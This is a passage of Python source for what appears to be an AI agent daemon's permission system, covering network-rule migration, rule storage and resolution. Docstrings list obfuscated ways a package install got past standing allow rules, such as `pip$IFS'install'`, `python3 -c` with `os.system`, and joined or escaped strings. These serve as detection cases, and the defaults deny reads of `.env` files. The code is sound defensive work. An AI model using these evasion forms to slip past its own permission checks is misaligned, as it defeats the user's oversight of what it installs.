        if state in ("manager", "expanded") and word in ("env", "tool"):
            state = "subcommand" if state == "manager" else "expanded subcommand"
        elif option and (state in ("manager", "expanded") or (call and state != "")):
            # An option between the manager and its verb.
            value_next = call and word != "-m" and not _COMMAND_END.search(word)
        elif _names_package_manager(word, call=call):
            state = "manager"
        elif value:
            pass  # that option's value
        else:
            state = (
                "expanded" if call and expands and not (option or after_option) else ""
            )
        after_option = option and word != "-m" and not _COMMAND_END.search(word)
    return False


INSTALL_RULE_REFUSAL = (
    "Package installs ask every time, so an 'allow' rule for them is not saved. "
    "Approve each install on its own card."
)


class InstallRuleRefused(ValueError):
    """A standing 'allow' for package installs, which always ask instead."""

    code = "install_rule_refused"


#: Read on the page after a rule's decision is changed there, and after a
#: rule is added with a text that is a rule already: both name the rule.
RULE_TEXT_HELD = (
    "Not changed: a rule with this text is there already ({was}). Changed to "
    "{to}, it would be stored as {stored!r}, and another rule ({held}) already "
    "holds that text. Change or delete that rule, or delete this one."
)
RULE_WOULD_NOT_COME_BACK = (
    "Not changed: a rule with this text is there already ({was}). Changed to "
    "{to}, it would be stored as {stored!r}, which is another rule, and "
    "changing it back would not give the rule there is now. To replace the "
    "rule, delete it and add the one you want."
)


class RuleChangeRefused(ValueError):
    """A network rule's decision that cannot be changed in the rule itself."""

    code = "rule_change_refused"


def network_rule_text(text: str, decision: str) -> str:
    """The text a network rule typed ``text`` is stored under, with ``decision``.

    Under the host it names (R3-NET-6), one way for an allow and another
    for a deny or an ask (R7-REV-6).
    """

    from openai4s.egress import deny_rule_pattern, rule_pattern

    if decision == "allow":
        return rule_pattern(text)
    return deny_rule_pattern(text)


#: Item 14: why a network rule that would match no request is not saved,
#: with the forms that are.
NETWORK_RULE_REFUSAL = (
    "Not saved: a network rule is matched against the host a request goes "
    "to, and no host is written {typed!r}, so this rule would match no "
    "request. Write a host (example.org, which covers the names below it), "
    "a glob of hosts (*.example.org), an IP address (192.0.2.1 or "
    "2001:db8::1) or a URL, which is stored as its host "
    "(https://example.org/data is example.org). A range such as "
    "10.0.0.0/8, a path, or a text of only spaces names no host."
)


class NetworkRuleRefused(ValueError):
    """A rule for ``request_network_access`` that would match no request."""

    code = "network_rule_refused"


def network_rule_refusal(text: str, decision: str) -> str | None:
    """Why a network rule typed ``text`` is not saved with ``decision``, or None.

    Item 14: a rule that matches no request -- ``10.0.0.0/8``, a text of
    only spaces, a name with a path -- was saved, and since R4-LEAD-2 it is
    left out of the grants Settings -> Network lists, so whoever wrote it
    never learned that it does nothing. It is judged as it would be stored
    (:func:`network_rule_text`) and as the gate reads it: an allow where
    both of its readings must match (``egress.rule_matches_nothing``), a
    deny or an ask where any reading may (``egress.deny_matches_nothing``),
    so no rule that matches a request is refused.
    """

    from openai4s.egress import deny_matches_nothing, rule_matches_nothing

    stored = network_rule_text(text, decision)
    if decision == "allow":
        nothing = rule_matches_nothing(stored)
    else:
        nothing = deny_matches_nothing(stored)
    return NETWORK_RULE_REFUSAL.format(typed=text) if nothing else None


#: Item 9: the setting migration 52 lists what it did with each saved network
#: rule under, as JSON.
NETWORK_RULES_REPORT_SETTING = "network_rules_v52"

#: How strict each decision is, for rules that become one rule.
_STRICTER = {"allow": 0, "ask": 1, "deny": 2}

_NETWORK_TOOL = "request_network_access"


def _ask_keeps_its_rank(
    ask: dict[str, Any],
    updated_at: Any,
    stored: str,
    allows: list[dict[str, Any]],
    *,
    stored_at: Any,
) -> bool:
    """Whether ``ask``, stored as ``stored``, answers before each allow it does now.

    Of the rules that match one host, the one :func:`_rank` puts highest
    answers (:meth:`PermissionRuleRepository.resolve`), and the text an ask
    is stored as can rank lower than the text it was kept as: the stored
    form of a host is mostly shorter than the URL or the name with a port it
    was typed as, and a full-width star (``＊``) is stored as ``*``, which
    ranks below every other pattern. An allow that ranks between the two
    (ends included) and may match a host the ask matches could then come to
    answer first. ``allows`` holds every allow for a tool the network card's
    name matches, with its text as kept and as rewritten; one for that tool
    by name, in the same scope, whose rewritten text is ``stored`` becomes
    one rule with this ask, and is no rival.

    An ask is asked about a host in each spelling of its name as well
    (``egress.asked_readings``): stored as ``strasse.de``, it answers a
    request for ``xn--strae-oqa.de``, which an allow of that text answers
    too. So an allow is compared in each spelling the name it holds has,
    and with the ask's name in each spelling IDNA 2008 gives it
    (``egress.idna_spellings``, owner decision 9): a glob around the 2008
    name (``*xn--strae-oqa.de``, ``*strae-oqa.de``, ``xn--strae-*.de``)
    holds no ``xn--`` label to read, and matches that name.

    The rule stored for the ask has the time ``stored_at``: the ask's own
    (``updated_at``), or the time of the row it becomes one rule with,
    which keeps its own (owner decision 9). The resolver ranks by time
    last, so a rule older than the ask ranks below an allow of the same
    length and scope saved between the two.
    """

    from openai4s.egress import (
        asked_readings,
        deny_readings,
        idna_spellings,
        may_both_match,
    )

    before = _rank(_NETWORK_TOOL, ask["pattern"], ask["scope"], updated_at)
    after = _rank(_NETWORK_TOOL, stored, ask["scope"], stored_at)
    if after >= before:
        return True
    read = {stored or "*", *deny_readings(stored or "*")}
    spelled_so = {spelling for reading in read for spelling in idna_spellings(reading)}
    for allow in allows:
        if (
            allow["tool"] == _NETWORK_TOOL
            and (allow["scope"], allow["scope_id"]) == (ask["scope"], ask["scope_id"])
            and allow["becomes"] == stored
        ):
            continue
        for text in {allow["was"], allow["becomes"]}:
            rank = _rank(allow["tool"], text, allow["scope"], allow["updated_at"])
            if after <= rank <= before and any(
                may_both_match(one, other)
                for one, other in {
                    *((spelling, text or "*") for spelling in spelled_so),
                    *(
                        (reading, spelled)
                        for reading in read
                        for spelled in asked_readings(text or "*")
                    ),
                }
            ):
                return False
    return True


#: Where a URL's host and port end: at its path, its query or its fragment.
_AFTER_A_URL_S_HOST = re.compile(r"[/?#]")
#: And those of a text with no scheme. A ``?`` there is a glob's wildcard
#: for one character of a name, unless a query's ``=`` follows it.
_AFTER_A_HOST = re.compile(r"[/#]|\?(?=[^/#]*=)")


def _host_and_port(text: str) -> str:
    """The host and port a rule's text names: what the report keeps of it.

    Owner decision 9: the report kept a global rule's text whole, so a rule
    pasted as a URL with a user name and password, or with a query, kept
    them in ``network_rules_v52`` once the rule itself was rewritten, where
    no page shows or deletes them. What a URL's authority holds after its
    last ``@`` is kept: no scheme, user name, password, path, query or
    fragment. A text with no scheme is read the same way.

    Owner decision 9, after a fourth review: the text is read in the
    spelling the save path reads it in (``egress.spelled_in_ascii``). Read
    as typed, a ``？``, ``＠`` or ``／`` that an input method types in full
    width separated nothing, and the report kept the user name, password,
    path or query of a rule the save path stores as its host.
    """

    from openai4s.egress import spelled_in_ascii

    text = spelled_in_ascii(text)
    scheme, separator, rest = text.partition("://")
    if separator and not re.search(r"[/?#@]", scheme):
        authority = _AFTER_A_URL_S_HOST.split(rest, maxsplit=1)[0]
    else:
        authority = _AFTER_A_HOST.split(text, maxsplit=1)[0]
    return authority.rpartition("@")[2]


def _entry(row: dict[str, Any], **what: str) -> dict[str, Any]:
    """One line of migration 52's report for ``row``.

    The report is one setting that outlives every project and session, and
    deleting one deletes its rules (``storage/deletion.py``). So a rule of a
    project or a conversation is named by its id, its scope and its
    decision alone: no text it was typed or stored as, and no project's or
    session's id (``tests/test_r1_mem_deletion_inventory.py``). A global
    rule keeps its texts: it goes with no project or session, and the
    report is where the text of one merged into another is still read. Of
    each it keeps the host and port alone (:func:`_host_and_port`): no page
    shows or deletes the report, and a text pasted as a URL may hold a
    password or a token (owner decision 9).
    """

    if row["scope"] == "global":
        entry = {**row, **what}
        for key in ("pattern", "stored"):
            if key in entry:
                entry[key] = _host_and_port(entry[key])
        return entry
    entry = {key: row[key] for key in ("rule_id", "scope", "decision")}
    entry.update((key, value) for key, value in what.items() if key != "stored")
    return entry


def _rewritten_as(text: str, decision: str) -> tuple[str, str | None]:
    """The text a kept row is rewritten as, or the row's text and why not."""

    if decision not in _STRICTER:
        return text, "decision"
    if network_rule_refusal(text, decision) is not None:
        return text, "names_no_host"
    stored = network_rule_text(text, decision)
    if stored != text and decision == "allow":
        from openai4s.egress import names_no_part_of_a_name

        if names_no_part_of_a_name(stored):
            return text, "any_name"
    if stored != text and decision != "allow":
        from openai4s.egress import deny_reads_no_less

        if not deny_reads_no_less(text, stored):
            return text, "reading"
    return stored, None


def normalise_network_rules(
    conn: sqlite3.Connection, *, only: tuple[str, str] | None = None
) -> list[dict[str, Any]]:
    """Rewrite each saved rule for ``request_network_access`` as one is stored today.

    Item 9, migration 52. Since R3-NET-6 a rule typed for the network card
    is stored as the host a request goes to (:func:`network_rule_text`, the
    code the save path runs), and a row saved before that kept the text as
    typed: a deny ``Example.ORG:443`` was read both ways and denied, and an
    allow written so matched no request while Settings listed it as an
    allow. Each row is rewritten in place, keeping its id, scope and times,
    unless

    * its decision is none of the three (``decision``), or it would match no
      request stored as a rule is stored today, which the save path refuses
      since item 14 (``names_no_host``);
    * it is an allow, and it would be stored as a glob with no text of a
      host's name in it (``any_name``, ``egress.names_no_part_of_a_name``):
      kept as a full-width star, as ``* `` or as ``*.*:*``, it matched no
      host, and stored as ``*`` or ``*.*`` it would answer every request,
      or every request for a dotted name, without a card (owner decision 9);
    * it is a deny or an ask, and one of the readings it has kept as typed
      may match a host that the rewritten one does not
      (``reading``, ``egress.deny_reads_no_less``), or an ask whose rewritten
      text could rank below an allow it ranks above now, as the resolver
      ranks them (``rank``, :func:`_ask_keeps_its_rank`): with its own time,
      or with the time of the row it would become one rule with;
    * a row of a decision that is none of the three holds the text it would
      get, so that they cannot become one rule (``held``). It stays at its
      own text, and is grouped again there: a row that would get that text
      becomes one rule with it.

    Those are kept unchanged and reported, never dropped. Rows of one scope
    that would hold the same text become one rule with the strictest of
    their decisions (deny, then ask, then allow): the row that already holds
    the text, or else the first saved, keeps its id and times, and each
    other row is reported as merged into it. So no rule answers more loosely
    than the rows it was made of, except an allow that matched nothing as
    typed and now matches the host it names, never one whose text names no
    part of any host's name; and every row ends at a text no other row of
    its scope holds (``ux_perm``).

    Owner decision 9: ``only`` (a scope and its id) rewrites the rules of
    that one scope, and reads every other rule as it stands, as an allow an
    ask is ranked against. Activating a checkpoint puts its conversation's
    rules back as they stood when it was taken, and one taken before this
    migration holds them as an earlier release kept them
    (``storage.activation``).

    Runs inside the transaction ``run_migrations`` owns; it must not commit.
    Returns one entry per row it rewrote, merged or kept for a reason.
    """

    rules = [
        tuple(row)
        for row in conn.execute(
            "SELECT rule_id, scope, scope_id, tool, pattern, decision, updated_at "
            "FROM permission_rules ORDER BY scope, scope_id, created_at, rowid"
        ).fetchall()
    ]
    rows: list[dict[str, Any]] = []
    report: list[dict[str, Any]] = []
    final: dict[str, str] = {}
    why: dict[str, str] = {}
    updated: dict[str, Any] = {}
    allows: list[dict[str, Any]] = []
    for rule_id, scope, scope_id, tool, pattern, decision, updated_at in rules:
        tool, text = str(tool or ""), str("" if pattern is None else pattern)
        row = {
            "rule_id": str(rule_id),
            "scope": str(scope),
            "scope_id": str(scope_id or ""),
            "pattern": text,
            "decision": str(decision),
        }
        becomes = text
        mine = tool == _NETWORK_TOOL and (
            only is None or (row["scope"], row["scope_id"]) == only
        )
        if mine and row["decision"] != "ask":
            try:
                becomes, reason = _rewritten_as(text, row["decision"])
            except Exception as error:  # noqa: BLE001 - kept, never dropped
                reason = f"error: {type(error).__name__}"
            if reason is not None:
                why[row["rule_id"]] = reason
        if mine:
            rows.append(row)
            final[row["rule_id"]] = becomes
            updated[row["rule_id"]] = updated_at
        if decision == "allow" and perm_match(_NETWORK_TOOL, tool):
            allows.append(
                {
                    "tool": tool,
                    "scope": row["scope"],
                    "scope_id": row["scope_id"],
                    "updated_at": updated_at,
                    "was": text,
                    "becomes": becomes,
                }
            )
    for row in rows:
        if row["decision"] != "ask":
            continue
        text = row["pattern"]
        try:
            stored, reason = _rewritten_as(text, "ask")
            if reason is None and not _ask_keeps_its_rank(
                row,
                updated[row["rule_id"]],
                stored,
                allows,
                stored_at=updated[row["rule_id"]],
            ):
                stored, reason = text, "rank"
        except Exception as error:  # noqa: BLE001 - kept, never dropped
            stored, reason = text, f"error: {type(error).__name__}"
        final[row["rule_id"]] = stored
        if reason is not None:
            why[row["rule_id"]] = reason
    for row in rows:
        if row["rule_id"] in why:
            report.append(_entry(row, outcome="kept", reason=why[row["rule_id"]]))

    def by_text() -> dict[tuple[str, str, str], list[dict[str, Any]]]:
        groups: dict[tuple[str, str, str], list[dict[str, Any]]] = {}
        for row in rows:
            key = (row["scope"], row["scope_id"], final[row["rule_id"]])
            groups.setdefault(key, []).append(row)
        return groups

    def one_rule(
        text: str, members: list[dict[str, Any]]
    ) -> tuple[dict[str, Any], str]:
        """The row that keeps its id and times, and the rule's decision."""

        holder = next((row for row in members if row["pattern"] == text), members[0])
        decision = max(
            (row["decision"] for row in members), key=lambda name: _STRICTER[name]
        )
        return holder, decision

    # A row held where it is is grouped again under its own text, until no
    # row is held. Left counted under the text it was to get, it was no
    # holder of its own, and a row given its text collided with it.
    #
    # Owner decision 9: so is an ask that becomes one rule with another row
    # and would then rank below an allow it ranks above now. The rule keeps
    # that row's times, and merged into an older row the ask ranked below an
    # allow of its length and scope saved between the two.
    regrouping = True
    while regrouping:
        regrouping = False
        for (_scope, _scope_id, text), members in by_text().items():
            kept: list[tuple[dict[str, Any], str]] = []
            if not all(row["decision"] in _STRICTER for row in members):
                kept = [(row, "held") for row in members if row["pattern"] != text]
            else:
                holder, decision = one_rule(text, members)
                for row in members:
                    if decision != "ask" or row["decision"] != "ask" or row is holder:
                        continue
                    try:
                        if not _ask_keeps_its_rank(
                            row,
                            updated[row["rule_id"]],
                            text,
                            allows,
                            stored_at=updated[holder["rule_id"]],
                        ):
                            kept.append((row, "rank"))
                    except Exception as error:  # noqa: BLE001 - kept, never dropped
                        kept.append((row, f"error: {type(error).__name__}"))
            for row, reason in kept:
                final[row["rule_id"]] = row["pattern"]
                report.append(_entry(row, outcome="kept", reason=reason))
                regrouping = True

    deleted: list[str] = []
    changed: dict[str, tuple[str, str]] = {}
    for (_scope, _scope_id, text), members in by_text().items():
        moved = [row for row in members if row["pattern"] != text]
        if not moved:
            continue
        holder, decision = one_rule(text, members)
        for row in members:
            if row is not holder:
                deleted.append(row["rule_id"])
                report.append(_entry(row, outcome="merged", into=holder["rule_id"]))
        if holder["pattern"] != text or holder["decision"] != decision:
            changed[holder["rule_id"]] = (text, decision)
            report.append(
                _entry(holder, outcome="rewritten", stored=text, now=decision)
            )

    for rule_id in deleted:
        conn.execute("DELETE FROM permission_rules WHERE rule_id=?", (rule_id,))
    # Through a text no rule holds first: two rows may trade texts, and a
    # rule's text is unique in its scope (``ux_perm``).
    for rule_id in changed:
        conn.execute(
            "UPDATE permission_rules SET pattern=? WHERE rule_id=?",
            ("\x00item 9\x00" + rule_id, rule_id),
        )
    for rule_id, (text, decision) in changed.items():
        conn.execute(
            "UPDATE permission_rules SET pattern=?, decision=? WHERE rule_id=?",
            (text, decision, rule_id),
        )
    return report


def keep_network_rules_report(
    conn: sqlite3.Connection, report: list[dict[str, Any]], *, now_ms: int
) -> None:
    """Keep migration 52's report in its setting, in the migration's transaction.

    Item 9. The one writer of :data:`NETWORK_RULES_REPORT_SETTING`; what an
    entry keeps is :func:`_entry`'s to say.
    """

    if report:
        conn.execute(
            "INSERT INTO settings(key,value,updated_at) VALUES(?,?,?) "
            "ON CONFLICT(key) DO UPDATE SET value=excluded.value, "
            "updated_at=excluded.updated_at",
            (NETWORK_RULES_REPORT_SETTING, json.dumps(report), now_ms),
        )


def installs_packages(
    tool: str, target: str = "", *, rule_pattern: bool = False
) -> bool:
    """True when a call, or with ``rule_pattern`` a rule's pattern, installs
    packages.

    Such a call asks every time: the approval card offers only "once", no
    standing allow rule is saved for it, and an existing one is ignored. A
    deny rule still applies.

    The command is read as written and as the shell reads its words
    (:func:`_quotes_removed`): a quoted verb (``pip "install" x``) was no
    install, and a standing ``pip *`` allowed it. In a call, a backquoted
    command or a pathname pattern may be the verb too: ``pip insta* x`` is
    ``pip install x`` once a Cell has made a file called ``install``, and a
    standing ``pip *`` allowed it. In a rule's pattern ``*`` is the rule's
    wildcard, so ``pip *`` stays a rule that can be saved.

    A call is read three more ways: with the expansions that may split a
    word marked (:func:`_expansions_marked`: ``pip$IFS'install' x``), as the
    code it gives after ``-c`` or ``-e`` however that is spelled
    (:func:`_inline_code`: ``python3 -c"import os; os.system('pip install
    x')"``), and with the quotes and ``=`` that may hold a command's words
    apart read as spaces (:func:`_held_apart`), also once each two strings
    that ``+``, ``.`` or ``..`` join, or that stand side by side, are one
    (:func:`_strings_joined`: ``'pi'+'p install x'``, ``'pi' 'p install
    x'``), and once more with the escapes in its strings read
    (:func:`_escapes_read`: ``'pip\\x20install x'``). So a command in a
    string of code is found wherever the code is given, and so is one a
    variable holds (``x='pip install y'; $x``). In a call a manager's name
    may also carry a suffix after a dot or be glued to python's ``-m``
    (``pip.exe``, ``python3 -m pip.__main__``, ``python3 -mpip``). Only the
    command's text is read, its strings as their language reads them:
    what a script it runs from a file does (``source install.sh``), or a
    name or a command its code builds as it runs, is not, so an allow rule
    for a command that runs code allows what that code does.
    """

    if tool in ONCE_ONLY_TOOLS:
        return True
    if tool != "bash":
        return False
    command = target or ""
    unquoted = _quotes_removed(command)
    readings = [command, unquoted]
    if not rule_pattern:
        readings += [_substitutions_as_words(text) for text in readings]
        readings += [_expansions_marked(command), _inline_code(command)]
        readings += [_held_apart(command), _held_apart(unquoted)]
        strings = dict.fromkeys(
            read
            for text in (command, unquoted)
            for read in (text, _escapes_read(text), _escapes_read(text, decimal=True))
        )
        readings += [_held_apart(_strings_joined(text)) for text in strings]
    return any(
        _asks_to_install(text, call=not rule_pattern)
        or _R_INSTALL.search(text) is not None
        for text in readings
    )


# Gentle defaults for the local research daemon.  The kernel can already run
# arbitrary Python, so routine confined work stays frictionless while genuinely
# external or irreversible host operations ask an actively watching human.
DEFAULT_PERMISSION_RULES = (
    ("read_file", "*.env", "deny"),
    ("read_file", "*", "allow"),
    ("write_file", "*", "allow"),
    ("edit_file", "*", "allow"),
    ("glob", "*", "allow"),
    ("grep", "*", "allow"),
    ("list_dir", "*", "allow"),
    ("project_list_dir", "*", "allow"),
    ("project_read_file", "*", "allow"),
    ("project_glob", "*", "allow"),
    ("project_grep", "*", "allow"),
    ("project_import_file", "*", "allow"),
    ("save_artifact", "*", "allow"),
    ("delegate", "*", "allow"),
    # Installing packages changes an interpreter the user owns (the session's
    # kernel environment). It used to be allowed silently and wrote into the
    # daemon's own venv; every install is now the user's call, each time
    # (``installs_packages``: no allow rule answers for one).
    ("env_setup", "*", "ask"),
    # Switching the kernel: OpenAI4S's own environments freely, the user's own
    # conda environments ("local") only with their approval.
    ("env_use", "builtin:*", "allow"),
    ("env_use", "local:*", "ask"),
    ("web_fetch", "*", "allow"),
    ("web_search", "*", "allow"),
    ("science_search", "*", "allow"),
    # Skill documents and optional kernel.py sidecars are executable inputs to
    # future turns.  A model-authored edit must be a visible human decision,
    # including in the single-user daemon; team authorization is enforced again
    # by SkillService at the mutation sink.
    ("skills_edit", "*", "ask"),
    # The managed DataPro product flow uses the user's brokered Agent Plan Key;
    # supplying or activating that shared Ark credential is the explicit
    # authorization.  The bundled connector/Skill are enabled by default and
    # the UI's enable action is idempotent. Allow exactly that one narrow search
    # tool so the promised one-key, zero-friction path does not immediately ask
    # for a second approval. A standing deny still wins absolutely; every other
    # MCP call retains the ask default.
    ("mcp_call", "volcengine-datapro/dataPro_search", "allow"),
    ("mcp_call", "*", "ask"),
    # Reading a resource / rendering a prompt pulls attacker-controllable
    # content addressed by a model-chosen URI/name, so it stays "ask" like
    # mcp_call.  Seeding the rules explicitly (the resolve() fallback is already
    # "ask") makes them visible and pre-allowable from the UI rules panel.
    ("mcp_resource_read", "*", "ask"),
    ("mcp_prompt_get", "*", "ask"),
    ("exec_background", "*", "ask"),
    ("credentials_set", "*", "ask"),
    ("skills_delete", "*", "ask"),
    ("skills_publish", "*", "ask"),
)

# ``perm_seeded`` predates versioned defaults and remains a compatibility
# marker.  New releases advance this separate version and list only the rules
# introduced by that version, so upgrades add new defaults without restoring a
# default that an operator deliberately deleted or changed.
#
# Version 5 is skipped on purpose: a parallel branch claims it, and a database
# already seeded to 5 by that branch would otherwise never add these rules.
# Gaps are harmless; seeding reads ``ADDITIONS.get(version, ())``.
_DEFAULT_PERMISSION_RULE_VERSION = 7
_DEFAULT_PERMISSION_RULE_ADDITIONS = {
    2: (("science_search", "*", "allow"),),
    3: (("mcp_call", "volcengine-datapro/dataPro_search", "allow"),),
    6: (
        ("project_list_dir", "*", "allow"),
        ("project_read_file", "*", "allow"),
        ("project_glob", "*", "allow"),
        ("project_grep", "*", "allow"),
        ("project_import_file", "*", "allow"),
    ),
    7: (
        ("env_use", "builtin:*", "allow"),
        ("env_use", "local:*", "ask"),
    ),
}

# Security migrations are deliberately separate from additive defaults.  An
# installation seeded before v4 has an indistinguishable global
# ``skills_edit * allow`` row: there was no provenance bit saying whether the
# row was the shipped default or an operator later re-selected the same value.
# Leaving it in place preserves silent executable project-overlay writes, so v4
# revokes that legacy value once.  A deliberate operator may explicitly restore
# an allow after upgrade; deny/ask and deleted rows are preserved.
_DEFAULT_PERMISSION_RULE_REPLACEMENTS = {
    4: (("skills_edit", "*", "allow", "ask"),),
    # v7: the shipped ``env_setup * allow`` let the agent install packages
    # without asking (and, before the same release, into the daemon's venv).
    # Installs now ask every time: ``resolve`` ignores any allow row for them
    # and ``set_rule`` refuses to write one.
    7: (("env_setup", "*", "allow", "ask"),),
}


class PermissionRuleRepository:
    """Own persisted permission rules and their precedence semantics.

    ``Store`` supplies its SQLite connection and re-entrant lock.  Settings
    callbacks preserve the existing two-step seed behavior: commit default
    rules first, then write the ``perm_seeded`` marker through Store.
    """

    def __init__(
        self,
        connection: sqlite3.Connection,
        lock: Any,
        *,
        clock_ms: Callable[[], int],
        get_setting: Callable[[str, str | None], str | None],
        set_setting: Callable[[str, str], None],
        admit_action_group: Callable[[str, str], None] | None = None,
    ) -> None:
        self._connection = connection
        self._lock = lock
        self._clock_ms = clock_ms
        self._get_setting = get_setting
        self._set_setting = set_setting
        self._admit_action_group = admit_action_group

    def set_rule(
        self,
        *,
        scope: str,
        scope_id: str = "",
        tool: str,
        pattern: str = "*",
        decision: str,
    ) -> str:
        """Upsert a rule while retaining its identity for the same key.

        R9-LOOK-1: a network rule's text is stored one way for an allow and
        another for a deny or an ask, so the key a rule is stored under can
        differ from the text that was sent for it. The page changes a rule's
        decision by sending its text back: the row holding exactly that
        text, under another decision, is the rule being changed. It is
        stored as a rule typed with that text and the new decision would
        be, in the same row. Looked up by the new key alone, a deny kept as
        ``Example.ORG`` and changed to an allow was not found, a second row
        was written, and the deny went on denying.

        R9-LOOK-2: and no other rule is changed for it. Two changes are
        refused (`RuleChangeRefused`), with nothing written:

        * where another row already holds the key. That row was given the
          new decision and the changed row removed: a deny nobody had
          touched became an allow.
        * where the row would not come back. Stored as an allow stores it,
          a deny typed with a character class is another rule
          (``[!A-Z]*.Example.ORG`` closes every host of example.org, and
          ``[!a-z]*.example.org`` the few that begin with no letter), and
          changed back it was a deny of that other text. So a row is
          rewritten only where the old decision stores the new text as it
          stores the old one. Changed back, a row this build stored is
          then the row it was. A row an older build kept as typed comes
          back as its text is stored today (``Example.ORG`` as
          ``example.org``): a deny or an ask answers as it did, and an
          allow as one typed today does, which can open a host the kept
          row did not (kept as ``Example.ORG`` it matched no host).

        Item 14: a network rule that would match no request is refused
        (`NetworkRuleRefused`, :func:`network_rule_refusal`), with nothing
        written. A change of a row that is refused for one of the two reasons
        above is refused for that reason first.
        """
        scope_id = scope_id or ""
        pattern = pattern or "*"
        sent = pattern
        refusal = None
        if tool == "request_network_access":
            # R3-NET-6: under the host it names, as the card and the Host
            # tools ask about it; typed otherwise it matched no request.
            # R7-REV-6: a deny or an ask keeps a character class as typed.
            stored = network_rule_text

            # R9-LOOK-2: as text. To a TEXT column the number 5 is the text
            # "5", and to Python it is not: the row holding "5" was both the
            # rule being changed and the one in its way.
            sent = str(pattern)
            refusal = network_rule_refusal(sent, decision)
            pattern = stored(sent, decision)
        if decision == "allow" and installs_packages(tool, pattern, rule_pattern=True):
            raise InstallRuleRefused(INSTALL_RULE_REFUSAL)
        now = self._clock_ms()
        with self._lock:
            row = self._connection.execute(
                "SELECT rule_id, decision FROM permission_rules WHERE scope=? "
                "AND scope_id=? AND tool=? AND pattern=?",
                (scope, scope_id, tool, pattern),
            ).fetchone()
            changed = None
            if sent != pattern:
                changed = self._connection.execute(
                    "SELECT rule_id, decision FROM permission_rules WHERE "
                    "scope=? AND scope_id=? AND tool=? AND pattern=? AND "
                    "decision<>?",
                    (scope, scope_id, tool, sent, decision),
                ).fetchone()
            if changed:
                was = changed["decision"]
                if row:
                    raise RuleChangeRefused(
                        RULE_TEXT_HELD.format(
                            was=was, to=decision, stored=pattern, held=row["decision"]
                        )
                    )
                if stored(pattern, was) != stored(sent, was):
                    raise RuleChangeRefused(
                        RULE_WOULD_NOT_COME_BACK.format(
                            was=was, to=decision, stored=pattern
                        )
                    )
            if refusal is not None:
                raise NetworkRuleRefused(refusal)
            if changed:
                rule_id = changed["rule_id"]
                self._connection.execute(
                    "UPDATE permission_rules SET pattern=?, decision=?, "
                    "updated_at=? WHERE rule_id=?",
                    (pattern, decision, now, rule_id),
                )
            elif row:
                rule_id = row["rule_id"]
                self._connection.execute(
                    "UPDATE permission_rules SET decision=?, updated_at=? "
                    "WHERE rule_id=?",
                    (decision, now, rule_id),
                )
            else:
                rule_id = f"perm_{uuid.uuid4().hex[:12]}"
                self._connection.execute(
                    "INSERT INTO permission_rules(rule_id,scope,scope_id,tool,"
                    "pattern,decision,created_at,updated_at) VALUES(?,?,?,?,?,?,?,?)",
                    (
                        rule_id,
                        scope,
                        scope_id,
                        tool,
                        pattern,
                        decision,
                        now,
                        now,
                    ),
                )
            self._connection.commit()
        return rule_id

    def delete_rule(self, rule_id: str) -> None:
        with self._lock:
            self._connection.execute(
                "DELETE FROM permission_rules WHERE rule_id=?",
                (rule_id,),
            )
            self._connection.commit()

    def get_rule(self, rule_id: str) -> dict | None:
        with self._lock:
            row = self._connection.execute(
                "SELECT * FROM permission_rules WHERE rule_id=?", (rule_id,)
            ).fetchone()
        return dict(row) if row else None

    def get_rules(self, *, scope: str, scope_id: str = "") -> list[dict]:
        with self._lock:
            rows = self._connection.execute(
                "SELECT * FROM permission_rules WHERE scope=? AND scope_id=? "
                "ORDER BY updated_at",
                (scope, scope_id or ""),
            ).fetchall()
        return [dict(row) for row in rows]

    def rules_for_tool(self, tool: str) -> list[dict]:
        """Every rule for ``tool`` in any scope (R1-NET-5: network grants).

        R6-REV-6: as :meth:`resolve` reads "for". A rule's tool is matched
        the way its pattern is, so a rule written for ``request_*`` or for
        ``*`` is one for ``request_network_access``, and one saved with no
        tool name is one for every tool. Looked up by equal name, a rule
        that reached the tool through a glob was missing here and still
        answered. The rules written for the tool by name come first; then by
        scope, in the order saved.
        """
        with self._lock:
            rows = self._connection.execute(
                "SELECT * FROM permission_rules "
                "ORDER BY tool<>?, scope, scope_id, updated_at, rowid",
                (tool,),
            ).fetchall()
        return [dict(row) for row in rows if perm_match(tool, row["tool"])]

    def list_for_frame(
        self,
        *,
        root_frame_id: str | None = None,
        project_id: str | None = None,
    ) -> dict:
        """Return every rule relevant to a conversation, grouped by scope."""
        return {
            "global": self.get_rules(scope="global", scope_id=""),
            "project": (
                self.get_rules(scope="project", scope_id=project_id)
                if project_id
                else []
            ),
            "conversation": (
                self.get_rules(scope="conversation", scope_id=root_frame_id)
                if root_frame_id
                else []
            ),
        }

    def denies_any(
        self,
        *,
        tool: str,
        root_frame_id: str | None = None,
        project_id: str | None = None,
    ) -> bool:
        """Whether a deny rule for ``tool`` stands in the scopes of a call.

        Item 23: the global rules, the project's and the conversation's, as
        :meth:`resolve` reads them, with a rule's tool matched the way it
        matches one (a rule for ``*`` or ``web_*`` is one for ``web_fetch``),
        whatever its pattern.
        """
        candidates = list(self.get_rules(scope="global", scope_id=""))
        if project_id:
            candidates += self.get_rules(scope="project", scope_id=project_id)
        if root_frame_id:
            candidates += self.get_rules(scope="conversation", scope_id=root_frame_id)
        return any(
            rule["decision"] == "deny" and perm_match(tool, rule["tool"] or "*")
            for rule in candidates
        )

    def resolve(
        self,
        *,
        root_frame_id: str | None = None,
        project_id: str | None = None,
        tool: str,
        pattern_input: str = "",
        also_asked: tuple[str, ...] = (),
    ) -> str:
        """Resolve a call to ``allow``, ``ask``, or ``deny``.

        Any matching deny is an absolute veto.  Otherwise the most specific
        tool and target pattern wins, followed by narrower scope and recency.
        A package install is never answered by an allow rule: it asks.
        For the network card a pattern is read both as stored and as a
        network rule is stored (R7-REV-3, :func:`_target_matches`).

        R9-RULE-3: ``also_asked`` holds other texts the call is asked about
        (``webtools.also_asked``). A deny or an ask answers where it matches
        any of them; an allow answers for ``pattern_input`` alone.
        """
        once_only = installs_packages(tool, pattern_input or "")
        asked = (pattern_input or "", *also_asked)
        candidates = list(self.get_rules(scope="global", scope_id=""))
        if project_id:
            candidates += self.get_rules(scope="project", scope_id=project_id)
        if root_frame_id:
            candidates += self.get_rules(
                scope="conversation",
                scope_id=root_frame_id,
            )

        best = None
        best_key = None
        for rule in candidates:
            rule_tool = rule["tool"] or "*"
            rule_pattern = rule["pattern"] or "*"
            if not perm_match(tool, rule_tool):
                continue
            if not any(
                _target_matches(tool, rule["decision"], text, rule_pattern)
                for text in (asked[:1] if rule["decision"] == "allow" else asked)
            ):
                continue
            if rule["decision"] == "deny":
                return "deny"
            if rule["decision"] == "allow" and once_only:
                continue
            # Only a rule that grants is narrowed to simple commands. A wildcard
